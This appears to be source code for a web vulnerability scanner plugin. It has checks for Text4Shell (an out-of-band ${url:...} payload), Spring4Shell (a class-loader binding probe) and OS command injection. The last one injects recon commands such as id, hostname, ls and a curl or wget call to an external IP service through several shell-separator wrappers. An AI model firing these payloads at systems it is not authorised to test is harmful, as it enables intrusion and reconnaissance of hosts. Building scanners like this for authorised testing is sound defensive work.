import { continueWith, defineCheck, done, Severity, type Finding } from "engine";

import { createOobCheck } from "../_shared/oob-check";
import { extractParameters, type Parameter } from "../../utils";
import { keyStrategy } from "../../utils/key";
import { randomHex } from "../../utils/crypto-lite";
import { Tags } from "../tags";

// ===========================================================================
// Text4Shell — CVE-2022-42889 (Apache Commons Text StringSubstitutor)
// ===========================================================================
//
// Commons Text interpolation evaluates `${...}` lookups. The `url` / `dns`
// lookups reach out to an attacker host, which a unique OOB callback confirms
// benignly — no command is run, only a lookup is forced. (The `${script:...}`
// lookup would be true RCE; we deliberately do NOT send it.)

export const text4shell = createOobCheck({
  id: "text4shell",
  name: "Text4Shell (CVE-2022-42889)",
  description: "Confirms Commons Text interpolation via a unique OOB lookup (benign; no command executed)",
  tags: [Tags.RCE, Tags.TEMPLATE, Tags.INJECTION],
  severity: Severity.CRITICAL,
  payload: (host) => `\${url:UTF-8:http://${host}/}`,
  oracle:
    "A unique callback followed a Commons Text ${url:...} interpolation, confirming the vulnerable StringSubstitutor path. Remote code execution is reachable via the ${script:...} lookup, which this check does not exercise.",
});

// ===========================================================================
// Spring4Shell — CVE-2022-22965 (Spring Core data binding -> classLoader)
// ===========================================================================
//
// Benign, non-destructive detection. The weaponized PoC writes a JSP webshell
// via `class.module.classLoader.resources...`; we never do that. Instead we
// probe the vulnerable data-binding path with an inert property: on a
// vulnerable Spring+Tomcat the malformed `class.module.classLoader.*` binding
// throws and returns HTTP 400, while a benign control property does not. The
// status differential is a candidate, not proof of code execution.

const SPRING_PROBE = "class.module.classLoader.DefaultAssertionStatus=nonsense";
const SPRING_CONTROL = "offensia.control.property.unused=nonsense";

function appendQuery(existing: string, extra: string): string {
  return existing.length > 0 ? `${existing}&${extra}` : extra;
}

export const spring4shell = defineCheck<{ done: boolean }>(({ step }) => {
  step("probe", async (state, context) => {
    const request = context.target.request;

    const baselineSpec = request.toSpec();
    const controlSpec = request.toSpec();
    controlSpec.setQuery(appendQuery(controlSpec.getQuery(), SPRING_CONTROL));
    const probeSpec = request.toSpec();
    probeSpec.setQuery(appendQuery(probeSpec.getQuery(), SPRING_PROBE));

    try {
      const baseline = await context.sdk.requests.send(baselineSpec);
      const control = await context.sdk.requests.send(controlSpec);
      const probe = await context.sdk.requests.send(probeSpec);

      const baselineCode = baseline.response?.getCode();
      const controlCode = control.response?.getCode();
      const probeCode = probe.response?.getCode();
      if (baselineCode === undefined || probeCode === undefined) return done({ state });

      // Vulnerable signal: the crafted classLoader binding rejects with 400,
      // but the baseline and a benign control property do not. A server that
      // 400s on any unknown property (control also 400) is not a signal.
      const probeRejects = probeCode === 400;
      const baselineOk = baselineCode !== 400;
      const controlOk = controlCode !== 400;

      if (probeRejects && baselineOk && controlOk) {
        const finding: Finding = {
          name: "Spring4Shell (CVE-2022-22965) data-binding candidate",
          description:
            `The crafted Spring data-binding property \`class.module.classLoader.DefaultAssertionStatus\` ` +
            `made the endpoint return **HTTP 400**, while the baseline returned ${baselineCode} and a benign ` +
            `control property returned ${controlCode ?? "n/a"}. This matches the Spring Core class-loader ` +
            `binding reachable in CVE-2022-22965 (Spring MVC/WebFlux on JDK 9+ with a vulnerable Spring, ` +
            `typically on Tomcat).\n\n` +
            `**Why candidate, not confirmed:** full confirmation requires writing a JSP webshell via ` +
            `\`class.module.classLoader.resources.context.parent.pipeline.first.*\`, which is destructive and ` +
            `**deliberately not performed** by this plugin. Validate in a lab with a benign marker file.\n\n` +
            `**Fix:** upgrade Spring Framework to 5.3.18 / 5.2.20 or later.`,
          severity: Severity.MEDIUM,
          validationStatus: "suspected",
          correlation: { requestID: probe.request.getId(), locations: [] },
        };
        return done({ findings: [finding], state });
      }
    } catch {
      // network error — ignore
    }
    return done({ state });
  });

  return {
    metadata: {
      id: "spring4shell",
      name: "Spring4Shell (CVE-2022-22965)",
      description: "Benign data-binding differential for Spring Core class-loader injection (no webshell written)",
      type: "active",
      tags: [Tags.RCE, Tags.FRAMEWORK, Tags.INJECTION],
      severities: [Severity.MEDIUM],
      aggressivity: { minRequests: 2, maxRequests: 3 },
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({ done: false }),
    when: () => true,
  };
});

// ===========================================================================
// Benign RCE recon — read-only host reconnaissance over a confirmed injection
// ===========================================================================
//
// When an OS command-injection point echoes output in-band, run a fixed set of
// READ-ONLY reconnaissance commands and capture the result between unique
// markers. Strictly non-destructive: identity, hostname, internal/external IP,
// working directory and a directory listing. No writes, no deletes, no shells
// opened. This is the "benign RCE" the operator asked for: prove execution by
// showing the remote host, nothing more.

type ReconState = {
  targets: Parameter[];
  targetIndex: number;
  wrapperIndex: number;
  startMarker: string;
  endMarker: string;
};

// Read-only recon. External IP is best-effort via a short-timeout request the
// target makes to a public echo service; it is skipped silently if unavailable.
function reconCommand(start: string, end: string): string {
  return [
    `echo ${start}`,
    `id`,
    `echo HOST=$(hostname 2>/dev/null)`,
    `echo INT_IP=$(hostname -I 2>/dev/null || hostname -i 2>/dev/null)`,
    `echo EXT_IP=$(curl -s --max-time 3 https://api.ipify.org 2>/dev/null || wget -qO- --timeout=3 https://api.ipify.org 2>/dev/null)`,
    `echo CWD=$(pwd 2>/dev/null)`,
    `echo DIRS=$(ls -a 2>/dev/null | head -30 | tr '\\n' ',')`,
    `echo ${end}`,
  ].join("; ");
}

const WRAPPERS: Array<(original: string, cmd: string) => string> = [
  (o, c) => `${o}; ${c}`,
  (o, c) => `${o} | ${c}`,
  (o, c) => `${o}\n${c}`,
  (o, c) => `${o} && ${c}`,
  (o, c) => `${o}$(${c})`,
  (o, c) => `${o}' ; ${c} ; '`,
  (o, c) => `${o}" ; ${c} ; "`,
];

function extractRecon(body: string, start: string, end: string): string | undefined {
  const startIdx = body.indexOf(start);
  if (startIdx === -1) return undefined;
  const endIdx = body.indexOf(end, startIdx + start.length);
  if (endIdx === -1) return undefined;
  return body.slice(startIdx + start.length, endIdx).trim();
}

export const rceRecon = defineCheck<ReconState>(({ step }) => {
  step("build", (state, context) => {
    const targets = extractParameters(context);
    if (targets.length === 0) return done({ state });
    const nonce = randomHex(4);
    return continueWith({
      nextStep: "probe",
      state: {
        ...state,
        targets,
        targetIndex: 0,
        wrapperIndex: 0,
        startMarker: `o4xR${nonce}START`,
        endMarker: `o4xR${nonce}END`,
      },
    });
  });

  step("probe", async (state, context) => {
    if (state.targetIndex >= state.targets.length) return done({ state });
    const param = state.targets[state.targetIndex];
    if (param === undefined) return done({ state });

    if (state.wrapperIndex >= WRAPPERS.length) {
      return continueWith({
        nextStep: "probe",
        state: { ...state, targetIndex: state.targetIndex + 1, wrapperIndex: 0 },
      });
    }

    const wrapper = WRAPPERS[state.wrapperIndex]!;
    const cmd = reconCommand(state.startMarker, state.endMarker);
    const injected = wrapper(param.value, cmd);

    try {
      const { request, response } = await context.sdk.requests.send(param.inject(injected));
      const body = response?.getBody()?.toText() ?? "";
      const recon = extractRecon(body, state.startMarker, state.endMarker);
      if (recon !== undefined) {
        const finding: Finding = {
          name: `OS Command Injection (benign RCE recon) in parameter '${param.name}'`,
          description:
            `Read-only commands executed on the remote host via parameter \`${param.name}\` and their output ` +
            `was returned in-band. Only reconnaissance commands were run (identity, hostname, internal/external ` +
            `IP, working directory, directory listing) — no writes, deletes or interactive shell.\n\n` +
            `**Recovered host context:**\n\`\`\`\n${recon.slice(0, 2000)}\n\`\`\`\n\n` +
            `**Impact:** confirmed remote code execution. **Fix:** never pass user input to a shell; use ` +
            `parameterised process APIs with an allow-list.`,
          severity: Severity.CRITICAL,
          validationStatus: "exploitable",
          correlation: { requestID: request.getId(), locations: [] },
        };
        return done({ findings: [finding], state });
      }
    } catch {
      // network error — continue
    }

    return continueWith({
      nextStep: "probe",
      state: { ...state, wrapperIndex: state.wrapperIndex + 1 },
    });
  });

  return {
    metadata: {
      id: "rce-recon",
      name: "OS Command Injection — benign host recon",
      description:
        "On an in-band command-injection point, runs read-only recon (hostname, internal/external IP, directories) to prove execution. No writes.",
      type: "active",
      tags: [Tags.COMMAND_EXECUTION, Tags.RCE, Tags.RECON],
      severities: [Severity.CRITICAL],
      aggressivity: { minRequests: 1, maxRequests: "Infinity" },
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({ targets: [], targetIndex: 0, wrapperIndex: 0, startMarker: "", endMarker: "" }),
    when: () => true,
  };
});
